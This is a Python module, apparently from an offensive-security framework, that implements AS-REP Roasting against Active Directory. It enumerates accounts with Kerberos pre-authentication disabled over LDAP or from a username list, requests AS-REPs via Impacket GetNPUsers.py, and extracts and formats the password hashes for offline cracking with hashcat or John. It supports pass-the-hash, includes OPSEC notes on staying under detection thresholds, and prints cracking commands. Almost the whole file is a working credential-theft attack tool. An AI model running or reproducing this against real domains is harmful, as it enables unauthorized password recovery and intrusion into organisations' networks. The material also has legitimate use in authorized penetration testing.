"""
winxploit.modules.credential.kerberos.asreproast - AS-REP Roasting
====================================================================

Implements the **AS-REP Roasting** technique (MITRE ATT&CK T1558.004) which
targets Active Directory accounts that have the ``DONT_REQUIRE_PREAUTH``
flag set in their ``userAccountControl`` attribute.

**Mechanism**:

When Kerberos pre-authentication is disabled for an account, any user
(even unauthenticated) can send an AS-REQ for that account and receive
an AS-REP containing an encrypted timestamp.  This encrypted data can be
cracked offline to recover the account's plaintext password.

1. **Authenticated mode**: Query LDAP for accounts with the
   ``DONT_REQUIRE_PREAUTH`` (UAC bit 0x400000) flag set.
2. **Unauthenticated mode**: Attempt AS-REQ without pre-auth for each
   username in a supplied user list.
3. Send ``AS-REQ`` without ``PA-ENC-TIMESTAMP`` for each candidate.
4. If the KDC returns ``AS-REP`` (instead of ``KRB_ERROR`` requiring
   pre-auth), capture the encrypted portion.
5. Format as ``$krb5asrep$23$user@REALM:checksum$edata`` for offline
   cracking with hashcat (mode 18200) or John the Ripper.

**OPSEC Considerations**:

- AS-REP Roasting generates minimal network traffic -- typically one
  AS-REQ per target account.
- Failed requests (accounts that *do* require pre-auth) produce Kerberos
  ``KDC_ERR_PREAUTH_REQUIRED`` errors, which are normal and generally
  not logged.
- Unauthenticated mode does not require any domain credentials but
  requires a username list.
- Fewer requests than Kerberoasting, making it harder to detect via
  volume-based analytics.
- Windows Security Event 4768 may be generated on success.

**Prerequisites**:

- Network access to the Domain Controller on port 88 (Kerberos).
- For authenticated enumeration: valid domain credentials and LDAP access
  (port 389).
- For unauthenticated mode: a list of valid domain usernames.

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# UAC flag that disables Kerberos pre-authentication
_UAC_DONT_REQUIRE_PREAUTH = 0x400000

# UAC flag for disabled accounts
_UAC_ACCOUNTDISABLE = 0x0002

# LDAP filter for AS-REP Roastable accounts
_LDAP_ASREP_FILTER = (
    "(&(objectCategory=person)(objectClass=user)"
    "(userAccountControl:1.2.840.113556.1.4.803:=4194304)"
    "(!(userAccountControl:1.2.840.113556.1.4.803:=2)))"
)

# Kerberos error codes
_KRB_ERR_PREAUTH_REQUIRED = 25  # KDC_ERR_PREAUTH_REQUIRED
_KRB_ERR_CLIENT_NOT_FOUND = 6   # KDC_ERR_C_PRINCIPAL_UNKNOWN
_KRB_ERR_RESPONSE_TOO_BIG = 52  # KRB_ERR_RESPONSE_TOO_BIG

# Encryption type for AS-REP hash extraction
_ETYPE_RC4_HMAC = 23
_ETYPE_AES256_CTS = 18

# hashcat modes
_HASHCAT_ASREP_RC4 = 18200
_HASHCAT_ASREP_AES256 = 19700


class ASREPRoastModule(BaseModule):
    """AS-REP Roasting for accounts without Kerberos pre-authentication.

    This module discovers and exploits Active Directory accounts that do not
    require Kerberos pre-authentication. It supports both authenticated
    (LDAP-based enumeration) and unauthenticated (username-list-based)
    operation modes.

    Typical usage (authenticated)::

        use credential/kerberos/asreproast
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME jsmith
        set PASSWORD Welcome1
        run

    Typical usage (unauthenticated)::

        use credential/kerberos/asreproast
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERS_FILE /tmp/domain_users.txt
        run
    """

    # -- Module metadata ----------------------------------------------------

    name = "credential/kerberos/asreproast"
    description = (
        "AS-REP Roasting -- extract hashes for accounts without "
        "Kerberos pre-authentication"
    )
    authors = [
        "Will Schroeder (@harmj0y, original research)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1558/004/",
        "https://www.harmj0y.net/blog/activedirectory/roasting-as-reps/",
        "https://github.com/fortra/impacket/blob/main/examples/GetNPUsers.py",
        "https://hashcat.net/wiki/doku.php?id=example_hashes",
    ]
    mitre_attack = ["T1558.004"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "AS-REQ Kerberos traffic to DC (port 88) without pre-auth",
        "LDAP queries for userAccountControl (authenticated mode only)",
        "Windows Security Event 4768 (Kerberos Authentication Ticket Request)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain (e.g. corp.local)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username for authenticated LDAP enumeration",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authenticated enumeration",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash authentication (LM:NT or NT only)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="USERS_FILE",
            description="Path to file containing usernames (one per line) for unauthenticated mode",
            option_type=OptionType.PATH,
            required=False,
        )
        self.register_option(
            name="OUTPUT_FILE",
            description="Path to write extracted AS-REP hashes",
            option_type=OptionType.PATH,
            required=False,
        )
        self.register_option(
            name="OUTPUT_FORMAT",
            description="Hash output format for cracking tools",
            option_type=OptionType.ENUM,
            required=True,
            default="hashcat",
            choices=["hashcat", "john"],
        )
        self.register_option(
            name="LDAP_PORT",
            description="LDAP port on the Domain Controller",
            option_type=OptionType.PORT,
            required=True,
            default=389,
        )
        self.register_option(
            name="KRB_PORT",
            description="Kerberos port on the Domain Controller",
            option_type=OptionType.PORT,
            required=True,
            default=88,
        )
        self.register_option(
            name="REQUEST_RC4",
            description="Prefer RC4-HMAC encryption (easier to crack)",
            option_type=OptionType.BOOLEAN,
            required=True,
            default=True,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify connectivity and determine the attack mode.

        - If credentials are provided, attempts authenticated LDAP enumeration
          to find AS-REP roastable accounts.
        - If USERS_FILE is provided, verifies the file exists and contains
          usernames.
        - Checks Kerberos port reachability.
        """
        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        users_file = self.get_option("USERS_FILE")
        krb_port = self.get_option("KRB_PORT")

        details_parts: list[str] = []
        requirements: list[str] = []

        # Determine attack mode
        authenticated = bool(username and (password or ntlm_hash))
        has_userlist = bool(users_file)

        if not authenticated and not has_userlist:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details=(
                    "Either provide domain credentials (USERNAME + PASSWORD/NTLM_HASH) "
                    "for authenticated enumeration, or set USERS_FILE for "
                    "unauthenticated mode"
                ),
                requirements=["USERNAME + PASSWORD/NTLM_HASH or USERS_FILE"],
            )

        # Check Kerberos port
        krb_ok = await self._check_port(session, rhost, krb_port)
        if krb_ok:
            details_parts.append(f"Kerberos port {krb_port} is open")
        else:
            requirements.append(f"Kerberos port {krb_port} is not reachable")
            return CheckResult(
                vulnerable=False,
                confidence=0.8,
                details="; ".join(details_parts) if details_parts else "Kerberos port check failed",
                requirements=requirements,
            )

        if authenticated:
            details_parts.append(f"Mode: Authenticated LDAP enumeration as {domain}\\{username}")

            # Check LDAP port
            ldap_port = self.get_option("LDAP_PORT")
            ldap_ok = await self._check_port(session, rhost, ldap_port)
            if ldap_ok:
                details_parts.append(f"LDAP port {ldap_port} is open")
            else:
                requirements.append(f"LDAP port {ldap_port} is not reachable for enumeration")

            # Try to count AS-REP roastable accounts
            count = await self._count_asrep_accounts(
                session, rhost, ldap_port, domain, username, password, ntlm_hash,
            )
            if count is not None:
                if count > 0:
                    details_parts.append(
                        f"Found {count} account(s) with DONT_REQUIRE_PREAUTH"
                    )
                    return CheckResult.likely_vulnerable(
                        confidence=0.95,
                        details="; ".join(details_parts),
                    )
                else:
                    return CheckResult(
                        vulnerable=False,
                        confidence=0.9,
                        details="No accounts with DONT_REQUIRE_PREAUTH found",
                    )

        if has_userlist:
            details_parts.append(f"Mode: Unauthenticated with user list {users_file}")
            user_count = self._count_lines_in_file(users_file)
            if user_count is not None and user_count > 0:
                details_parts.append(f"User list contains {user_count} username(s)")
            elif user_count == 0:
                requirements.append("User list file is empty")
            else:
                requirements.append(f"Cannot read user list file: {users_file}")

        if requirements:
            return CheckResult(
                vulnerable=False,
                confidence=0.5,
                details="; ".join(details_parts),
                requirements=requirements,
            )

        return CheckResult(
            vulnerable=True,
            confidence=0.7,
            details="; ".join(details_parts),
        )

    async def run(self, session: Any) -> ModuleResult:
        """Execute the AS-REP Roasting workflow."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        hashes: list[str] = []

        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        users_file = self.get_option("USERS_FILE")
        output_file = self.get_option("OUTPUT_FILE")
        output_format = self.get_option("OUTPUT_FORMAT")
        ldap_port = self.get_option("LDAP_PORT")
        krb_port = self.get_option("KRB_PORT")
        request_rc4 = self.get_option("REQUEST_RC4")

        authenticated = bool(username and (password or ntlm_hash))
        has_userlist = bool(users_file)

        output_lines.append("=" * 72)
        output_lines.append("  AS-REP Roasting -- Pre-Auth Disabled Account Exploitation")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:     {rhost}")
        output_lines.append(f"  Domain:        {domain}")
        if authenticated:
            output_lines.append(f"  Auth user:     {domain}\\{username}")
            output_lines.append("  Mode:          Authenticated LDAP enumeration")
        else:
            output_lines.append("  Mode:          Unauthenticated (user list)")
            output_lines.append(f"  Users file:    {users_file}")
        output_lines.append(f"  Output format: {output_format}")
        output_lines.append("")

        if not authenticated and not has_userlist:
            return ModuleResult.failure(
                error=(
                    "No attack mode configured. Set USERNAME + PASSWORD/NTLM_HASH "
                    "for authenticated mode, or USERS_FILE for unauthenticated mode"
                ),
                output="\n".join(output_lines),
            )

        try:
            # ------------------------------------------------------------------
            # Step 1: Identify candidate accounts
            # ------------------------------------------------------------------
            candidate_users: list[dict[str, Any]] = []

            if authenticated:
                output_lines.append("[*] Step 1: Querying LDAP for accounts with DONT_REQUIRE_PREAUTH ...")
                candidate_users = await self._enumerate_asrep_accounts(
                    session, rhost, ldap_port, domain, username, password, ntlm_hash,
                )
                if not candidate_users:
                    # Fallback: try GetNPUsers.py
                    output_lines.append("[*]   LDAP query returned no results, trying GetNPUsers ...")
                    candidate_users = await self._enumerate_via_getnpusers(
                        session, rhost, domain, username, password, ntlm_hash,
                    )

                if candidate_users:
                    output_lines.append(
                        f"[+]   Found {len(candidate_users)} AS-REP roastable account(s)"
                    )
                else:
                    return ModuleResult.failure(
                        error="No accounts with DONT_REQUIRE_PREAUTH found via LDAP",
                        output="\n".join(output_lines),
                    )
            else:
                output_lines.append(f"[*] Step 1: Loading usernames from {users_file} ...")
                usernames = self._load_usernames(users_file)
                if not usernames:
                    return ModuleResult.failure(
                        error=f"No usernames loaded from {users_file}",
                        output="\n".join(output_lines),
                    )
                output_lines.append(f"[+]   Loaded {len(usernames)} username(s)")
                candidate_users = [
                    {"samAccountName": u, "source": "userlist"} for u in usernames
                ]

            output_lines.append("")

            # Display candidates
            output_lines.append("  {:<30} {:<20} {}".format(
                "USERNAME", "SOURCE", "STATUS"
            ))
            output_lines.append("  " + "-" * 70)

            # ------------------------------------------------------------------
            # Step 2: Send AS-REQ without pre-auth for each candidate
            # ------------------------------------------------------------------
            output_lines.append("")
            output_lines.append("[*] Step 2: Sending AS-REQ without pre-authentication ...")
            output_lines.append("")

            success_count = 0
            preauth_required_count = 0
            not_found_count = 0
            error_count = 0

            for candidate in candidate_users:
                target_user = candidate.get("samAccountName", "")
                candidate.get("source", "ldap")

                if not target_user:
                    continue

                output_lines.append(f"[*]   Trying {target_user} ...")

                result = await self._send_asreq_no_preauth(
                    session, rhost, krb_port, domain, target_user, request_rc4,
                )

                if result is None:
                    output_lines.append(f"[-]     ERROR: No response for {target_user}")
                    error_count += 1
                    continue

                status = result.get("status", "unknown")

                if status == "success":
                    # ----------------------------------------------------------
                    # Step 3: Capture AS-REP encrypted part
                    # ----------------------------------------------------------
                    raw_hash = result.get("hash", "")
                    etype = result.get("etype", _ETYPE_RC4_HMAC)

                    if raw_hash:
                        # --------------------------------------------------
                        # Step 4: Format hash for cracking tool
                        # --------------------------------------------------
                        formatted = self._format_asrep_hash(
                            target_user, domain.upper(), raw_hash, etype, output_format,
                        )
                        hashes.append(formatted)
                        success_count += 1

                        output_lines.append(
                            f"[+]     SUCCESS: AS-REP captured (etype {etype})"
                        )

                        credentials.append(CredentialInfo(
                            cred_type="kerberos_asrep_hash",
                            domain=domain,
                            username=target_user,
                            value=formatted,
                            source="AS-REP Roasting (no pre-auth)",
                        ))
                    else:
                        output_lines.append("[-]     AS-REP received but hash extraction failed")
                        error_count += 1

                elif status == "preauth_required":
                    output_lines.append(f"[-]     Pre-auth required for {target_user}")
                    preauth_required_count += 1

                elif status == "not_found":
                    output_lines.append(f"[-]     User {target_user} not found in domain")
                    not_found_count += 1

                else:
                    output_lines.append(f"[-]     Unexpected status for {target_user}: {status}")
                    error_count += 1

            output_lines.append("")
            output_lines.append("[*] Request summary:")
            output_lines.append(f"      Successful AS-REP captures:  {success_count}")
            output_lines.append(f"      Pre-auth required (skipped): {preauth_required_count}")
            output_lines.append(f"      User not found:              {not_found_count}")
            output_lines.append(f"      Errors:                      {error_count}")

            if not hashes:
                return ModuleResult.failure(
                    error="No AS-REP hashes could be extracted",
                    output="\n".join(output_lines),
                )

            # ------------------------------------------------------------------
            # Write output file
            # ------------------------------------------------------------------
            artifacts: list[Artifact] = []
            if output_file:
                output_lines.append("")
                output_lines.append(f"[*] Writing hashes to {output_file} ...")
                write_ok = self._write_hashes_to_file(output_file, hashes)
                if write_ok:
                    output_lines.append(f"[+] Wrote {len(hashes)} hash(es) to {output_file}")
                    artifacts.append(Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=output_file,
                        action=ArtifactAction.CREATED,
                        description=f"AS-REP roast hashes ({output_format} format)",
                    ))
                else:
                    output_lines.append(f"[-] Failed to write to {output_file}")

            # ------------------------------------------------------------------
            # Summary
            # ------------------------------------------------------------------
            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  AS-REP ROAST RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Candidates tested:        {len(candidate_users)}")
            output_lines.append(f"  AS-REP hashes extracted:  {len(hashes)}")
            output_lines.append(f"  Output format:            {output_format}")
            if output_file:
                output_lines.append(f"  Output file:              {output_file}")
            output_lines.append("")
            output_lines.append("  Cracking tips:")
            output_lines.append(
                f"    hashcat -m 18200 {output_file or 'asrep_hashes.txt'} wordlist.txt"
            )
            output_lines.append(
                f"    john --format=krb5asrep {output_file or 'asrep_hashes.txt'} --wordlist=wordlist.txt"
            )
            output_lines.append("=" * 72)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"AS-REP Roasting failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "domain": domain,
                "dc": rhost,
                "mode": "authenticated" if authenticated else "unauthenticated",
                "candidates_tested": len(candidate_users),
                "hashes_extracted": len(hashes),
                "preauth_required": preauth_required_count,
                "users_not_found": not_found_count,
                "output_format": output_format,
                "output_file": output_file,
                "hashes": hashes,
                "vulnerable_accounts": [
                    c.username for c in credentials
                ],
            },
            credentials_found=credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1558.004"],
            next_recommended=[
                "auxiliary/crack/hashcat",
                "auxiliary/crack/john",
                "credential/kerberos/kerberoast",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Internal helpers -- network
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(self, session: Any, host: str, port: int) -> bool:
        """Return ``True`` if *host*:*port* is reachable."""
        try:
            safe_host = sanitize_command_arg(host)
            stdout, _, rc = await self._exec(
                session,
                f"powershell -NoProfile -Command "
                f"\"(Test-NetConnection -ComputerName {safe_host} -Port {port} "
                f"-WarningAction SilentlyContinue).TcpTestSucceeded\"",
            )
            return rc == 0 and stdout.strip().lower() == "true"
        except Exception:
            return False

    # ======================================================================
    # Internal helpers -- LDAP enumeration
    # ======================================================================

    async def _count_asrep_accounts(
        self,
        session: Any,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
    ) -> int | None:
        """Return a count of accounts with DONT_REQUIRE_PREAUTH, or ``None``."""
        cmd = self._build_getnpusers_cmd(
            rhost, domain, username, password, ntlm_hash, request=False,
        )
        try:
            stdout, _, rc = await self._exec(session, cmd)
            if rc != 0:
                return None
            # Count non-header, non-empty lines that look like usernames
            count = 0
            for line in stdout.splitlines():
                line = line.strip()
                if (
                    line
                    and not line.startswith("[")
                    and not line.startswith("Impacket")
                    and not line.startswith("Name")
                    and not line.startswith("-")
                ):
                    count += 1
            return count
        except Exception:
            return None

    async def _enumerate_asrep_accounts(
        self,
        session: Any,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
    ) -> list[dict[str, Any]]:
        """Query LDAP for accounts with DONT_REQUIRE_PREAUTH flag set.

        Returns a list of dicts with at minimum ``samAccountName`` and
        ``source`` keys.
        """
        base_dn = self._domain_to_base_dn(domain)
        safe_rhost = sanitize_command_arg(rhost)
        safe_domain = sanitize_command_arg(domain)
        safe_username = sanitize_command_arg(username)
        safe_password = sanitize_command_arg(password or "").replace("'", "\\'")
        safe_base_dn = sanitize_command_arg(base_dn)

        script = (
            f"python3 -c \"\n"
            f"import ldap3, json, sys\n"
            f"s = ldap3.Server('{safe_rhost}', port={ldap_port}, get_info=ldap3.ALL)\n"
            f"c = ldap3.Connection(s, user='{safe_domain}\\\\{safe_username}', "
            f"password='{safe_password}', auto_bind=True)\n"
            f"c.search('{safe_base_dn}', '{_LDAP_ASREP_FILTER}', "
            f"attributes=['sAMAccountName','userAccountControl','pwdLastSet',"
            f"'memberOf','description'])\n"
            f"results = []\n"
            f"for entry in c.entries:\n"
            f"    results.append({{\n"
            f"        'samAccountName': str(entry.sAMAccountName),\n"
            f"        'userAccountControl': int(str(entry.userAccountControl)) "
            f"if hasattr(entry, 'userAccountControl') else 0,\n"
            f"        'pwdLastSet': str(entry.pwdLastSet) if hasattr(entry, 'pwdLastSet') else 'N/A',\n"
            f"        'description': str(entry.description) if hasattr(entry, 'description') else '',\n"
            f"        'source': 'ldap',\n"
            f"    }})\n"
            f"print(json.dumps(results))\n"
            f"c.unbind()\n"
            f"\""
        )

        try:
            stdout, _, rc = await self._exec(session, script)
            if rc == 0 and stdout.strip():
                import json
                return json.loads(stdout.strip())
        except Exception as exc:
            import logging
            logging.getLogger(__name__).debug(
                "AS-REP LDAP enumeration failed: %s", exc
            )

        return []

    async def _enumerate_via_getnpusers(
        self,
        session: Any,
        rhost: str,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
    ) -> list[dict[str, Any]]:
        """Enumerate AS-REP roastable accounts using Impacket GetNPUsers.py."""
        cmd = self._build_getnpusers_cmd(
            rhost, domain, username, password, ntlm_hash, request=False,
        )

        try:
            stdout, _, rc = await self._exec(session, cmd)
            if rc != 0:
                return []
            return self._parse_getnpusers_output(stdout)
        except Exception:
            return []

    def _parse_getnpusers_output(self, output: str) -> list[dict[str, Any]]:
        """Parse GetNPUsers.py table output into structured account data."""
        accounts: list[dict[str, Any]] = []
        in_table = False

        for line in output.splitlines():
            line = line.strip()

            if not line:
                continue

            # Skip informational lines
            if line.startswith("[") or line.startswith("Impacket"):
                continue

            # Detect table header
            if line.startswith("Name") and "MemberOf" in line:
                in_table = True
                continue

            # Skip separator
            if line.startswith("---"):
                continue

            if in_table and line:
                parts = line.split()
                if parts:
                    accounts.append({
                        "samAccountName": parts[0],
                        "source": "getnpusers",
                    })

            # Also check for hash output lines
            if line.startswith("$krb5asrep$"):
                # Extract username from hash
                match = re.match(r'\$krb5asrep\$\d+\$([^@:]+)', line)
                if match:
                    user = match.group(1)
                    if not any(a["samAccountName"] == user for a in accounts):
                        accounts.append({
                            "samAccountName": user,
                            "source": "getnpusers",
                        })

        return accounts

    # ======================================================================
    # Internal helpers -- Kerberos AS-REQ
    # ======================================================================

    async def _send_asreq_no_preauth(
        self,
        session: Any,
        rhost: str,
        krb_port: int,
        domain: str,
        target_user: str,
        prefer_rc4: bool,
    ) -> dict[str, Any] | None:
        """Send an AS-REQ without pre-authentication for *target_user*.

        Returns a dict with keys:
        - ``status``: ``"success"`` | ``"preauth_required"`` | ``"not_found"`` | ``"error"``
        - ``hash``: The raw hash string (only if status == "success")
        - ``etype``: Encryption type used

        Uses Impacket's GetNPUsers.py with the ``-request`` flag.
        """
        cmd = self._build_getnpusers_cmd(
            rhost, domain, None, None, None,
            request=True,
            target_user=target_user,
            no_pass=True,
        )

        try:
            stdout, stderr, rc = await self._exec(session, cmd)
            combined = stdout + "\n" + stderr

            # Check for specific error conditions
            if "KDC_ERR_PREAUTH_REQUIRED" in combined:
                return {"status": "preauth_required", "hash": "", "etype": 0}

            if "KDC_ERR_C_PRINCIPAL_UNKNOWN" in combined:
                return {"status": "not_found", "hash": "", "etype": 0}

            if "Client not found" in combined or "principal unknown" in combined.lower():
                return {"status": "not_found", "hash": "", "etype": 0}

            # Look for the AS-REP hash in the output
            for line in combined.splitlines():
                line = line.strip()
                if line.startswith("$krb5asrep$"):
                    etype = self._extract_etype_from_hash(line)
                    return {
                        "status": "success",
                        "hash": line,
                        "etype": etype,
                    }

            # If GetNPUsers ran but no hash was found
            if rc == 0 and "Kerberos" not in stderr:
                return {"status": "error", "hash": "", "etype": 0}

            return None
        except Exception:
            return None

    @staticmethod
    def _extract_etype_from_hash(hash_line: str) -> int:
        """Extract the encryption type from an AS-REP hash string.

        Expected format: ``$krb5asrep$<etype>$user@REALM:...``
        """
        match = re.match(r'\$krb5asrep\$(\d+)\$', hash_line)
        if match:
            return int(match.group(1))
        return _ETYPE_RC4_HMAC

    # ======================================================================
    # Internal helpers -- hash formatting
    # ======================================================================

    def _format_asrep_hash(
        self,
        username: str,
        realm: str,
        raw_hash: str,
        etype: int,
        output_format: str,
    ) -> str:
        """Format an AS-REP hash for the target cracking tool.

        The hashcat/john format for AS-REP (mode 18200) is::

            $krb5asrep$23$user@REALM:checksum$edata

        Args:
            username:      Target username.
            realm:         Kerberos realm (uppercase domain).
            raw_hash:      Raw hash string from GetNPUsers output.
            etype:         Encryption type.
            output_format: ``"hashcat"`` or ``"john"``.

        Returns:
            Formatted hash string.
        """
        # If the raw hash is already in the correct format, use it directly
        if raw_hash.startswith("$krb5asrep$"):
            if output_format == "john":
                return f"{username}:{raw_hash}"
            return raw_hash

        # Build the hash from components
        hash_str = f"$krb5asrep${etype}${username}@{realm}:{raw_hash}"

        if output_format == "john":
            return f"{username}:{hash_str}"

        return hash_str

    # ======================================================================
    # Internal helpers -- file I/O
    # ======================================================================

    @staticmethod
    def _load_usernames(filepath: str) -> list[str]:
        """Load usernames from a text file (one per line).

        Strips whitespace and skips empty lines and comments (lines
        starting with ``#``).
        """
        usernames: list[str] = []
        try:
            with open(filepath, encoding="utf-8") as fh:
                for line in fh:
                    line = line.strip()
                    if line and not line.startswith("#"):
                        usernames.append(line)
        except OSError:
            pass
        return usernames

    @staticmethod
    def _write_hashes_to_file(path: str, hashes: list[str]) -> bool:
        """Write extracted hashes to a local file."""
        try:
            with open(path, "w", encoding="utf-8") as fh:
                for h in hashes:
                    fh.write(h + "\n")
            return True
        except OSError:
            return False

    @staticmethod
    def _count_lines_in_file(filepath: str) -> int | None:
        """Return the number of non-empty lines in *filepath*, or ``None``."""
        try:
            count = 0
            with open(filepath, encoding="utf-8") as fh:
                for line in fh:
                    if line.strip() and not line.startswith("#"):
                        count += 1
            return count
        except OSError:
            return None

    # ======================================================================
    # Internal helpers -- command builders
    # ======================================================================

    def _build_getnpusers_cmd(
        self,
        rhost: str,
        domain: str,
        username: str | None,
        password: str | None,
        ntlm_hash: str | None,
        request: bool = False,
        target_user: str | None = None,
        no_pass: bool = False,
    ) -> str:
        """Build the Impacket ``GetNPUsers.py`` command string."""
        safe_domain = sanitize_command_arg(domain)
        safe_rhost = sanitize_command_arg(rhost)

        if username and password:
            safe_user = sanitize_command_arg(username)
            safe_pw = sanitize_command_arg(password)
            auth = f"{safe_domain}/{safe_user}:{safe_pw}"
        elif username:
            safe_user = sanitize_command_arg(username)
            auth = f"{safe_domain}/{safe_user}"
        else:
            auth = f"{safe_domain}/"

        parts = ["GetNPUsers.py", auth, f"-dc-ip {safe_rhost}"]

        if ntlm_hash:
            safe_hash = sanitize_command_arg(ntlm_hash)
            parts.append(f"-hashes {self._normalize_ntlm_hash(safe_hash)}")

        if no_pass and not password and not ntlm_hash:
            parts.append("-no-pass")

        if request:
            parts.append("-request")

        if target_user:
            safe_target = sanitize_command_arg(target_user)
            parts.append("-usersfile /dev/null")
            # Insert the target user directly in the auth string
            parts[1] = f"{safe_domain}/{safe_target}"
            if not password and not ntlm_hash:
                parts.append("-no-pass")

        parts.append("-format hashcat")

        return " ".join(parts)

    @staticmethod
    def _normalize_ntlm_hash(ntlm_hash: str) -> str:
        """Ensure the NTLM hash is in ``LM:NT`` format."""
        if ":" in ntlm_hash:
            return ntlm_hash
        if len(ntlm_hash) == 32:
            return f"aad3b435b51404eeaad3b435b51404ee:{ntlm_hash}"
        return ntlm_hash

    @staticmethod
    def _domain_to_base_dn(domain: str) -> str:
        """Convert ``corp.local`` to ``DC=corp,DC=local``."""
        return ",".join(f"DC={part}" for part in domain.split("."))
